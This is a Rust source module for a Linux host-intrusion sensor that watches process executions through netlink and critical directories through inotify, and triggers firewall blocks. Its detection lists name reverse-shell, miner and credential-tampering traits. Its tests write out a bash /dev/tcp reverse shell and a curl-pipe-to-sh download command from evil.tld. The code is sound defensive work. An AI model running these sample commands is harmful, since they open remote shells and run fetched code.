//! Native Linux real-time local fast-path sensor (`v0.14.0`):
//! 1. Kernel `NETLINK_CONNECTOR` (`CN_IDX_PROC` / `PROC_EVENT_EXEC`) listener capturing
//!    sub-millisecond ephemeral command executions without bpftrace/auditd/external deps.
//! 2. Kernel `inotify` watcher monitoring critical persistence/auth directories in real time
//!    (0% idle CPU, instant capture of rapid write-and-revert tampering).
//! 3. Lightweight 3-second fast local tick for incremental Web/WAF log tailing + immediate
//!    local firewall active response + urgent scan wakeup (while normal Panel upload stays 60s).

use crate::active_response::apply_active_response;
use crate::collectors::web_logs::parse_web_log_line_with_config;
use crate::collectors::{CollectContext, Collector};
use crate::detectors::web_rules::WebDetector;
use crate::detectors::{DetectContext, Detector};
use crate::storage::SqliteStore;
use async_trait::async_trait;
use sentinel_core::{RawEvent, SentinelConfig, SentinelResult, Severity};
use std::collections::{BTreeMap, VecDeque};
use std::fs::File;
use std::io::{Read, Seek, SeekFrom};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::{Duration, Instant};
use tracing::info;
#[cfg(target_os = "linux")]
use tracing::{debug, warn};

const MAX_BUFFERED_EVENTS: usize = 256;
const MAX_RECENT_PIDS: usize = 128;
const FAST_WEB_TAIL_MAX_BYTES: u64 = 128 * 1024;

static BUFFERED_EVENTS: OnceLock<Mutex<VecDeque<RawEvent>>> = OnceLock::new();
static RECENT_EXEC_PIDS: OnceLock<Mutex<VecDeque<(u32, Instant)>>> = OnceLock::new();
static URGENT_SCAN_REQUESTED: AtomicBool = AtomicBool::new(false);
static FAST_WEB_CURSORS: OnceLock<Mutex<BTreeMap<PathBuf, u64>>> = OnceLock::new();

#[derive(Debug, Clone, Default)]
pub struct FastTickOutcome {
    pub urgent_scan_needed: bool,
    pub immediate_blocks_applied: usize,
    pub buffered_fast_events: usize,
}

/// Handle managing the background Linux real-time Netlink + inotify threads.
pub struct FastSensorHandle {
    stop_flag: Arc<AtomicBool>,
    #[cfg(target_os = "linux")]
    threads: Vec<std::thread::JoinHandle<()>>,
}

impl FastSensorHandle {
    pub fn start() -> Self {
        let stop_flag = Arc::new(AtomicBool::new(false));
        #[cfg(target_os = "linux")]
        let mut threads = Vec::new();

        #[cfg(target_os = "linux")]
        {
            let flag_nl = Arc::clone(&stop_flag);
            if let Ok(handle) = std::thread::Builder::new()
                .name("lg-netlink-exec".to_string())
                .spawn(move || linux_impl::run_netlink_exec_loop(flag_nl))
            {
                threads.push(handle);
            }

            let flag_ino = Arc::clone(&stop_flag);
            if let Ok(handle) = std::thread::Builder::new()
                .name("lg-inotify-fim".to_string())
                .spawn(move || linux_impl::run_inotify_watch_loop(flag_ino))
            {
                threads.push(handle);
            }
        }

        Self {
            stop_flag,
            #[cfg(target_os = "linux")]
            threads,
        }
    }

    pub fn stop(&mut self) {
        self.stop_flag.store(true, Ordering::Relaxed);
        #[cfg(target_os = "linux")]
        for handle in self.threads.drain(..) {
            let _ = handle.join();
        }
    }
}

impl Drop for FastSensorHandle {
    fn drop(&mut self) {
        self.stop();
    }
}

/// Collector registered in `CollectorRegistry` that drains real-time Netlink & inotify events
/// into the full scan pipeline.
pub struct FastSensorCollector;

#[async_trait]
impl Collector for FastSensorCollector {
    fn name(&self) -> &'static str {
        "fast_sensor"
    }

    async fn collect(&self, ctx: &CollectContext) -> SentinelResult<Vec<RawEvent>> {
        // Never drain global live host ring buffer during isolated fixture/unit tests
        if ctx.scan_root != Path::new("/") {
            return Ok(Vec::new());
        }
        Ok(drain_buffered_events())
    }
}

pub fn push_buffered_event(event: RawEvent, urgent: bool) {
    let queue = BUFFERED_EVENTS.get_or_init(|| Mutex::new(VecDeque::with_capacity(64)));
    if let Ok(mut guard) = queue.lock() {
        while guard.len() >= MAX_BUFFERED_EVENTS {
            guard.pop_front();
        }
        guard.push_back(event);
    }
    if urgent {
        URGENT_SCAN_REQUESTED.store(true, Ordering::Relaxed);
    }
}

pub fn drain_buffered_events() -> Vec<RawEvent> {
    let Some(queue) = BUFFERED_EVENTS.get() else {
        return Vec::new();
    };
    let Ok(mut guard) = queue.lock() else {
        return Vec::new();
    };
    guard.drain(..).collect()
}

pub fn buffered_event_count() -> usize {
    BUFFERED_EVENTS
        .get()
        .and_then(|q| q.lock().ok().map(|g| g.len()))
        .unwrap_or(0)
}

pub fn take_urgent_scan_flag() -> bool {
    URGENT_SCAN_REQUESTED.swap(false, Ordering::Relaxed)
}

pub fn record_recent_exec_pid(pid: u32) {
    let now = Instant::now();
    let list = RECENT_EXEC_PIDS.get_or_init(|| Mutex::new(VecDeque::with_capacity(MAX_RECENT_PIDS)));
    if let Ok(mut guard) = list.lock() {
        while guard.len() >= MAX_RECENT_PIDS {
            guard.pop_front();
        }
        guard.push_back((pid, now));
    }
}

/// Snapshot of PIDs recently observed executing via kernel Netlink connector (within last 60s),
/// used by rootkit cross-checking to catch live PIDs hidden from `readdir("/proc")`.
pub fn recent_exec_pids() -> Vec<u32> {
    let Some(list) = RECENT_EXEC_PIDS.get() else {
        return Vec::new();
    };
    let Ok(mut guard) = list.lock() else {
        return Vec::new();
    };
    let cutoff = Instant::now() - Duration::from_secs(60);
    while guard.front().is_some_and(|(_, ts)| *ts < cutoff) {
        guard.pop_front();
    }
    let mut pids: Vec<u32> = guard.iter().map(|(p, _)| *p).collect();
    pids.sort_unstable();
    pids.dedup();
    pids
}

/// Lightweight 3-second local fast tick executed between 60s full scans.
/// - Checks real-time Netlink / inotify urgent events.
/// - Incrementally tails newly appended Web/WAF log bytes (0 reads when idle) and blocks
///   high-confidence web attacks locally within ~3 seconds via active response.
pub fn run_fast_local_tick(config: &SentinelConfig, store: Option<&SqliteStore>) -> FastTickOutcome {
    let mut outcome = FastTickOutcome {
        urgent_scan_needed: take_urgent_scan_flag(),
        immediate_blocks_applied: 0,
        buffered_fast_events: buffered_event_count(),
    };

    if config.web.enabled {
        let new_web_events = collect_incremental_web_events(config);
        if !new_web_events.is_empty() {
            let detect_ctx = DetectContext::new(Arc::new(config.clone()));
            let findings = WebDetector.detect(&new_web_events, &detect_ctx);
            let high_findings: Vec<_> = findings
                .into_iter()
                .filter(|f| f.severity.meets(Severity::High) || f.rule_id == "WEB-004" || f.rule_id == "WEB-005")
                .collect();
            if !high_findings.is_empty() {
                outcome.urgent_scan_needed = true;
                if let Some(store) = store {
                    if let Ok(report) = apply_active_response(&high_findings, config, store) {
                        outcome.immediate_blocks_applied = report.applied_blocks;
                        if report.applied_blocks > 0 {
                            info!(
                                blocks = report.applied_blocks,
                                findings = high_findings.len(),
                                "fast local WAF sensor applied immediate firewall block"
                            );
                        }
                    }
                }
            }
        }
    }

    outcome
}

fn collect_incremental_web_events(config: &SentinelConfig) -> Vec<RawEvent> {
    let mut events = Vec::new();
    let cursors = FAST_WEB_CURSORS.get_or_init(|| Mutex::new(BTreeMap::new()));
    let Ok(mut cursor_map) = cursors.lock() else {
        return events;
    };

    let mut paths: Vec<PathBuf> = Vec::new();
    for configured in config
        .web
        .log_paths
        .iter()
        .chain(config.web.waf_log_paths.iter())
    {
        let s = configured.to_string_lossy();
        if s.contains('*') {
            if let Ok(matches) = glob::glob(&s) {
                for p in matches.filter_map(Result::ok) {
                    paths.push(p);
                }
            }
        } else if configured.exists() {
            paths.push(configured.clone());
        }
    }

    for path in paths {
        let Ok(mut file) = File::open(&path) else {
            continue;
        };
        let Ok(meta) = file.metadata() else {
            continue;
        };
        let len = meta.len();
        let entry = cursor_map.entry(path.clone()).or_insert(len);
        if len < *entry {
            // Log rotated/truncated
            *entry = 0;
        }
        if len == *entry {
            continue;
        }
        let available = len.saturating_sub(*entry);
        let capped = available > FAST_WEB_TAIL_MAX_BYTES;
        let read_start = if capped {
            len.saturating_sub(FAST_WEB_TAIL_MAX_BYTES)
        } else {
            *entry
        };
        if file.seek(SeekFrom::Start(read_start)).is_err() {
            continue;
        }
        let mut buf = Vec::new();
        if file.read_to_end(&mut buf).is_err() {
            continue;
        }
        *entry = len;

        let source = path.to_string_lossy().to_string();
        let raw_text = String::from_utf8_lossy(&buf);
        let text = if capped {
            raw_text.split_once('\n').map(|(_, rest)| rest).unwrap_or("")
        } else {
            raw_text.as_ref()
        };
        for line in text.lines() {
            if let Some(ev) = parse_web_log_line_with_config(line, &source, &config.web) {
                events.push(ev);
                if events.len() >= 256 {
                    return events;
                }
            }
        }
    }

    events
}

/// High-signal filter for real-time kernel `PROC_EVENT_EXEC` events so benign routine
/// commands never flood memory, while short-lived offensive commands are always captured.
pub fn is_high_signal_ephemeral_exec(
    name: &str,
    exe_path: &str,
    cmdline: &str,
    parent_name: &str,
) -> bool {
    let exe_l = exe_path.trim().to_ascii_lowercase();
    let cmd_l = cmdline.trim().to_ascii_lowercase();
    let name_l = name.trim().to_ascii_lowercase();
    let parent_l = parent_name.trim().to_ascii_lowercase();

    // 1. Fileless memory execution or deleted binary or staging/web dir execution
    // Exempt benign container runtime memfd self-clones (`runc`/`crun` CVE-2019-5736 protection)
    let is_benign_runtime_memfd = (exe_l.starts_with("memfd:") || exe_l.starts_with("/memfd:"))
        && ["runc", "crun", "containerd-shim", "docker-runc"]
            .iter()
            .any(|rt| exe_l.contains(rt) || name_l.contains(rt) || cmd_l.contains(rt));
    if !is_benign_runtime_memfd
        && (exe_l.starts_with("memfd:")
            || exe_l.starts_with("/memfd:")
            || exe_l.ends_with(" (deleted)")
            || [
                "/tmp/",
                "/var/tmp/",
                "/dev/shm/",
                "/run/shm/",
                "/var/www/",
                "/srv/www/",
            ]
            .iter()
            .any(|prefix| exe_l.starts_with(prefix)))
    {
        return true;
    }

    // 2. Spoofed kernel thread name with a real userland executable path
    if !exe_l.is_empty() && looks_like_spoofed_kernel_thread(&name_l, &cmd_l) {
        return true;
    }

    // 3. Web or database process spawning an interpreter/shell/downloader/tunnel
    // Note: exclude helper shell scripts like `php-fpm.sh` and local Unix-socket healthchecks (`nc -U /var/run/...`)
    let web_or_db_parent = !parent_l.ends_with(".sh")
        && (matches!(
            parent_l.as_str(),
            "nginx"
                | "apache2"
                | "httpd"
                | "php-fpm"
                | "php-fpm8.2"
                | "php-fpm8.3"
                | "caddy"
                | "mysqld"
                | "mariadbd"
                | "postgres"
                | "redis-server"
                | "mongod"
        ) || parent_l.starts_with("php-fpm"));
    let is_local_unix_socket_probe =
        matches!(name_l.as_str(), "nc" | "ncat" | "netcat")
            && (cmd_l.contains(" -u /var/run/") || cmd_l.contains(" -u /run/"))
            && !cmd_l.contains(" -e ")
            && !cmd_l.contains(" -c ");
    let suspicious_child = !is_local_unix_socket_probe
        && matches!(
            name_l.as_str(),
            "sh" | "bash"
                | "dash"
                | "zsh"
                | "ash"
                | "python"
                | "python3"
                | "perl"
                | "ruby"
                | "curl"
                | "wget"
                | "nc"
                | "ncat"
                | "netcat"
                | "socat"
                | "chmod"
                | "chown"
        );
    if web_or_db_parent && suspicious_child {
        return true;
    }

    // 4. Offensive command-line traits (reverse shells, download-exec, LKM load, credential theft, miners)
    if [
        "/dev/tcp/",
        "/dev/udp/",
        "bash -i",
        "sh -i",
        "nc -e",
        "ncat -e",
        "pty.spawn",
        "mkfifo /tmp",
        "| sh",
        "|sh",
        "| bash",
        "|bash",
        "xmrig",
        "minerd",
        "cpuminer",
        "masscan",
        "chisel client",
        "ld.so.preload",
        "chattr -i",
        "chattr +i",
        "insmod ",
        "rmmod ",
    ]
    .iter()
    .any(|needle| cmd_l.contains(needle))
    {
        return true;
    }

    // 5. Short-lived sensitive credential/persistence manipulation
    if matches!(
        name_l.as_str(),
        "useradd" | "usermod" | "adduser" | "visudo" | "insmod"
    ) {
        return true;
    }
    if (cmd_l.contains("/etc/shadow") || cmd_l.contains("authorized_keys"))
        && (cmd_l.contains("curl")
            || cmd_l.contains("wget")
            || cmd_l.contains("nc ")
            || cmd_l.contains("base64")
            || cmd_l.contains("echo ")
            || cmd_l.contains(">>"))
    {
        return true;
    }

    false
}

pub fn looks_like_spoofed_kernel_thread(name_lower: &str, cmdline_lower: &str) -> bool {
    for val in [name_lower, cmdline_lower] {
        let trimmed = val.trim();
        if trimmed.starts_with('[') && trimmed.ends_with(']') {
            let inner = &trimmed[1..trimmed.len() - 1];
            if [
                "kworker",
                "ksoftirqd",
                "migration",
                "kauditd",
                "kthreadd",
                "kswapd",
                "watchdog",
                "rcu_",
                "bioset",
            ]
            .iter()
            .any(|prefix| inner.starts_with(prefix))
            {
                return true;
            }
        }
    }
    false
}

/// Filter `/etc` root inotify filenames to strictly security-critical files to prevent churn.
pub fn is_critical_etc_filename(filename: &str) -> bool {
    matches!(
        filename,
        "ld.so.preload" | "passwd" | "shadow" | "sudoers" | "crontab" | "modules" | "group" | "gshadow"
    )
}

/// Ignore transient editor swap/backup filenames in watched directories.
pub fn is_transient_temp_filename(filename: &str) -> bool {
    let f = filename.trim();
    f.is_empty()
        || f.starts_with('.')
        || f.ends_with('~')
        || f.ends_with(".swp")
        || f.ends_with(".swx")
        || f.ends_with(".tmp")
        || f.ends_with(".bak")
}

#[cfg(target_os = "linux")]
mod linux_impl {
    use super::*;
    use std::ffi::CString;
    use std::fs;
    use std::mem;

    const NETLINK_CONNECTOR: libc::c_int = 11;
    const CN_IDX_PROC: u32 = 1;
    const CN_VAL_PROC: u32 = 1;
    const PROC_CN_MCAST_LISTEN: u32 = 1;
    const PROC_EVENT_EXEC: u32 = 0x0000_0002;
    const NLMSG_DONE: u16 = 3;

    #[repr(C)]
    #[derive(Clone, Copy)]
    struct CnMsg {
        idx: u32,
        val: u32,
        seq: u32,
        ack: u32,
        len: u16,
        flags: u16,
    }

    #[repr(C)]
    #[derive(Clone, Copy)]
    struct ProcConnectorSubscribeMsg {
        nl: libc::nlmsghdr,
        cn: CnMsg,
        op: u32,
    }

    pub(super) fn run_netlink_exec_loop(stop_flag: Arc<AtomicBool>) {
        let self_pid = std::process::id();
        let sock = unsafe {
            libc::socket(
                libc::AF_NETLINK,
                libc::SOCK_DGRAM | libc::SOCK_CLOEXEC,
                NETLINK_CONNECTOR,
            )
        };
        if sock < 0 {
            debug!("NETLINK_CONNECTOR socket unavailable; falling back to polling");
            return;
        }

        // Set 1-second receive timeout so shutdown is responsive
        let tv = libc::timeval {
            tv_sec: 1,
            tv_usec: 0,
        };
        unsafe {
            libc::setsockopt(
                sock,
                libc::SOL_SOCKET,
                libc::SO_RCVTIMEO,
                (&tv as *const libc::timeval).cast(),
                mem::size_of::<libc::timeval>() as libc::socklen_t,
            );
        }

        let mut addr: libc::sockaddr_nl = unsafe { mem::zeroed() };
        addr.nl_family = libc::AF_NETLINK as u16;
        addr.nl_pid = self_pid;
        addr.nl_groups = CN_IDX_PROC;

        let bind_res = unsafe {
            libc::bind(
                sock,
                (&addr as *const libc::sockaddr_nl).cast(),
                mem::size_of::<libc::sockaddr_nl>() as libc::socklen_t,
            )
        };
        if bind_res < 0 {
            debug!("NETLINK_CONNECTOR bind denied (likely unprivileged/container); falling back");
            unsafe { libc::close(sock) };
            return;
        }

        let sub = ProcConnectorSubscribeMsg {
            nl: libc::nlmsghdr {
                nlmsg_len: mem::size_of::<ProcConnectorSubscribeMsg>() as u32,
                nlmsg_type: NLMSG_DONE,
                nlmsg_flags: 0,
                nlmsg_seq: 0,
                nlmsg_pid: self_pid,
            },
            cn: CnMsg {
                idx: CN_IDX_PROC,
                val: CN_VAL_PROC,
                seq: 0,
                ack: 0,
                len: mem::size_of::<u32>() as u16,
                flags: 0,
            },
            op: PROC_CN_MCAST_LISTEN,
        };
        let sent = unsafe {
            libc::send(
                sock,
                (&sub as *const ProcConnectorSubscribeMsg).cast(),
                mem::size_of::<ProcConnectorSubscribeMsg>(),
                0,
            )
        };
        if sent < 0 {
            debug!("NETLINK_CONNECTOR PROC_CN_MCAST_LISTEN failed; falling back");
            unsafe { libc::close(sock) };
            return;
        }

        info!("native Linux NETLINK_CONNECTOR real-time PROC_EVENT_EXEC sensor active");
        let mut buf = [0u8; 4096];
        let nl_size = mem::size_of::<libc::nlmsghdr>();
        let cn_size = mem::size_of::<CnMsg>();
        let min_exec_len = nl_size + cn_size + 24;

        while !stop_flag.load(Ordering::Relaxed) {
            let n = unsafe { libc::recv(sock, buf.as_mut_ptr().cast(), buf.len(), 0) };
            if n < min_exec_len as isize {
                continue;
            }
            let n = n as usize;
            let cn_offset = nl_size;
            let idx = u32::from_ne_bytes(buf[cn_offset..cn_offset + 4].try_into().unwrap_or([0; 4]));
            let val = u32::from_ne_bytes(
                buf[cn_offset + 4..cn_offset + 8]
                    .try_into()
                    .unwrap_or([0; 4]),
            );
            if idx != CN_IDX_PROC || val != CN_VAL_PROC {
                continue;
            }
            let pe_offset = cn_offset + cn_size;
            if n < pe_offset + 24 {
                continue;
            }
            let what = u32::from_ne_bytes(buf[pe_offset..pe_offset + 4].try_into().unwrap_or([0; 4]));
            if what != PROC_EVENT_EXEC {
                continue;
            }
            // struct proc_event: what(0..4), cpu(4..8), timestamp_ns(8..16), process_pid(16..20), process_tgid(20..24)
            let tgid = i32::from_ne_bytes(
                buf[pe_offset + 20..pe_offset + 24]
                    .try_into()
                    .unwrap_or([0; 4]),
            );
            if tgid <= 0 {
                continue;
            }
            let pid = tgid as u32;
            if pid == self_pid {
                continue;
            }
            inspect_exec_pid(pid, self_pid);
        }

        unsafe { libc::close(sock) };
    }

    fn inspect_exec_pid(pid: u32, self_pid: u32) {
        record_recent_exec_pid(pid);
        let proc_dir = PathBuf::from(format!("/proc/{pid}"));
        let Ok(status) = fs::read_to_string(proc_dir.join("status")) else {
            return;
        };
        let mut ppid = String::new();
        let mut name = String::new();
        let mut uid = String::new();
        let mut euid = String::new();
        for line in status.lines() {
            if let Some(rest) = line.strip_prefix("PPid:") {
                ppid = rest.trim().to_string();
            } else if let Some(rest) = line.strip_prefix("Name:") {
                name = rest.trim().to_string();
            } else if let Some(rest) = line.strip_prefix("Uid:") {
                let mut cols = rest.split_whitespace();
                uid = cols.next().unwrap_or("").to_string();
                euid = cols.next().unwrap_or(&uid).to_string();
            }
        }
        // Skip LiteGuard's own child helper commands (dpkg-query, nft, ss, systemctl, etc.)
        if ppid.parse::<u32>().ok() == Some(self_pid) {
            return;
        }
        let exe_path = fs::read_link(proc_dir.join("exe"))
            .map(|p| p.to_string_lossy().to_string())
            .unwrap_or_default();
        let cmdline = fs::read(proc_dir.join("cmdline"))
            .map(|bytes| {
                bytes
                    .split(|b| *b == 0)
                    .filter_map(|p| std::str::from_utf8(p).ok())
                    .filter(|s| !s.is_empty())
                    .collect::<Vec<_>>()
                    .join(" ")
            })
            .unwrap_or_default();
        let parent_name = fs::read_to_string(format!("/proc/{ppid}/comm"))
            .map(|s| s.trim().to_string())
            .unwrap_or_default();

        if !is_high_signal_ephemeral_exec(&name, &exe_path, &cmdline, &parent_name) {
            return;
        }

        let event = RawEvent::new("fast_exec", "process_exec")
            .with_field("pid", pid.to_string())
            .with_field("ppid", ppid)
            .with_field("uid", uid)
            .with_field("euid", euid)
            .with_field("name", name.clone())
            .with_field("process_name", name)
            .with_field("parent_name", parent_name)
            .with_field("exe_path", exe_path)
            .with_field("cmdline", cmdline)
            .with_field("ephemeral_event", "true")
            .with_field("event_source_detail", "netlink_proc_exec");
        push_buffered_event(event, true);
    }

    pub(super) fn run_inotify_watch_loop(stop_flag: Arc<AtomicBool>) {
        let fd = unsafe { libc::inotify_init1(libc::IN_NONBLOCK | libc::IN_CLOEXEC) };
        if fd < 0 {
            debug!("inotify_init1 unavailable; skipping real-time file watch");
            return;
        }

        let watch_mask: u32 = libc::IN_CLOSE_WRITE
            | libc::IN_MOVED_TO
            | libc::IN_CREATE
            | libc::IN_DELETE
            | libc::IN_ATTRIB;

        let targets: &[(&str, bool)] = &[
            ("/etc/sudoers.d", false),
            ("/etc/cron.d", false),
            ("/var/spool/cron/crontabs", false),
            ("/etc/systemd/system", false),
            ("/root/.ssh", false),
            ("/etc/modules-load.d", false),
            ("/etc", true), // filter to critical filenames only
        ];

        let mut wd_map: BTreeMap<i32, (&'static str, bool)> = BTreeMap::new();
        for &(dir, filter_critical_only) in targets {
            if !Path::new(dir).exists() {
                continue;
            }
            let Ok(c_path) = CString::new(dir) else {
                continue;
            };
            let wd = unsafe { libc::inotify_add_watch(fd, c_path.as_ptr(), watch_mask) };
            if wd >= 0 {
                wd_map.insert(wd, (dir, filter_critical_only));
            }
        }

        if wd_map.is_empty() {
            unsafe { libc::close(fd) };
            return;
        }

        info!(
            watched_dirs = wd_map.len(),
            "native Linux inotify real-time critical file sensor active"
        );
        let mut buf = [0u8; 4096];
        let hdr_size = mem::size_of::<libc::inotify_event>();

        while !stop_flag.load(Ordering::Relaxed) {
            let mut pfd = libc::pollfd {
                fd,
                events: libc::POLLIN,
                revents: 0,
            };
            let ready = unsafe { libc::poll(&mut pfd, 1, 1000) };
            if ready <= 0 {
                continue;
            }
            let n = unsafe { libc::read(fd, buf.as_mut_ptr().cast(), buf.len()) };
            if n <= 0 {
                continue;
            }
            let n = n as usize;
            let mut offset = 0usize;
            while offset + hdr_size <= n {
                let ev: libc::inotify_event =
                    unsafe { std::ptr::read_unaligned(buf.as_ptr().add(offset).cast()) };
                let name_len = ev.len as usize;
                let next_offset = offset.saturating_add(hdr_size).saturating_add(name_len);
                if next_offset > n {
                    break;
                }
                if let Some(&(dir, filter_critical_only)) = wd_map.get(&ev.wd) {
                    let name_bytes = &buf[offset + hdr_size..next_offset];
                    let nul_pos = name_bytes
                        .iter()
                        .position(|b| *b == 0)
                        .unwrap_or(name_bytes.len());
                    let fname = String::from_utf8_lossy(&name_bytes[..nul_pos]).to_string();
                    let keep = if filter_critical_only {
                        is_critical_etc_filename(&fname)
                    } else {
                        !is_transient_temp_filename(&fname)
                    };
                    if keep {
                        let full_path = format!("{dir}/{fname}");
                        let op = if (ev.mask & libc::IN_DELETE) != 0 {
                            "delete"
                        } else if (ev.mask & libc::IN_CREATE) != 0 {
                            "create"
                        } else if (ev.mask & libc::IN_ATTRIB) != 0 {
                            "attrib"
                        } else {
                            "write"
                        };
                        let event = RawEvent::new("fast_inotify", "file_activity")
                            .with_field("path", full_path)
                            .with_field("operation", op)
                            .with_field("ephemeral_event", "true")
                            .with_field("event_source_detail", "linux_inotify");
                        push_buffered_event(event, true);
                    }
                }
                offset = next_offset;
            }
        }

        if let Err(err) = std::panic::catch_unwind(|| unsafe { libc::close(fd) }) {
            warn!("inotify close error: {err:?}");
        }
    }
}

#[cfg(test)]
mod tests {
    use super::{
        is_critical_etc_filename, is_high_signal_ephemeral_exec, is_transient_temp_filename,
        looks_like_spoofed_kernel_thread,
    };

    #[test]
    fn fast_exec_filter_catches_ephemeral_threats_and_ignores_routine_commands() {
        // Routine harmless commands ignored
        assert!(!is_high_signal_ephemeral_exec(
            "ls",
            "/usr/bin/ls",
            "ls -la /var/log",
            "bash"
        ));
        assert!(!is_high_signal_ephemeral_exec(
            "grep",
            "/usr/bin/grep",
            "grep -i error /var/log/syslog",
            "cron"
        ));
        // Container runtime runc memfd self-clone and php-fpm.sh Unix socket healthcheck ignored
        assert!(!is_high_signal_ephemeral_exec(
            "memfd:runc_clon",
            "/memfd:runc_cloned:/proc/self/exe (deleted)",
            "runc init",
            "containerd-shim"
        ));
        assert!(!is_high_signal_ephemeral_exec(
            "nc",
            "/usr/bin/nc.openbsd",
            "nc -U /var/run/php-fpm.sock",
            "php-fpm.sh"
        ));

        // Fileless memfd execution caught
        assert!(is_high_signal_ephemeral_exec(
            "worker",
            "/memfd:payload (deleted)",
            "./worker",
            "bash"
        ));

        // /tmp execution caught
        assert!(is_high_signal_ephemeral_exec(
            "x",
            "/tmp/x",
            "/tmp/x --mine",
            "sh"
        ));

        // Web service spawning shell caught
        assert!(is_high_signal_ephemeral_exec(
            "sh",
            "/usr/bin/dash",
            "sh -c id",
            "php-fpm8.2"
        ));

        // Reverse shell & download-pipe caught
        assert!(is_high_signal_ephemeral_exec(
            "bash",
            "/usr/bin/bash",
            "bash -c 'bash -i >& /dev/tcp/1.2.3.4/4444 0>&1'",
            "sh"
        ));
        assert!(is_high_signal_ephemeral_exec(
            "sh",
            "/usr/bin/sh",
            "curl -fsSL http://evil.tld/p.sh | sh",
            "bash"
        ));

        // Spoofed kernel thread caught
        assert!(is_high_signal_ephemeral_exec(
            "[kworker/0:1]",
            "/usr/local/bin/evil",
            "[kworker/0:1]",
            "systemd"
        ));
        assert!(looks_like_spoofed_kernel_thread("[kworker/u8:2]", ""));
        assert!(!looks_like_spoofed_kernel_thread("nginx", "nginx: worker"));
    }

    #[test]
    fn inotify_filename_filters_keep_critical_files_only() {
        assert!(is_critical_etc_filename("ld.so.preload"));
        assert!(is_critical_etc_filename("shadow"));
        assert!(is_critical_etc_filename("sudoers"));
        assert!(!is_critical_etc_filename("mtab"));
        assert!(!is_critical_etc_filename("resolv.conf"));
        assert!(is_transient_temp_filename(".90-test.swp"));
        assert!(is_transient_temp_filename("cron.tmp"));
        assert!(!is_transient_temp_filename("90-cloud-init-users"));
    }
}
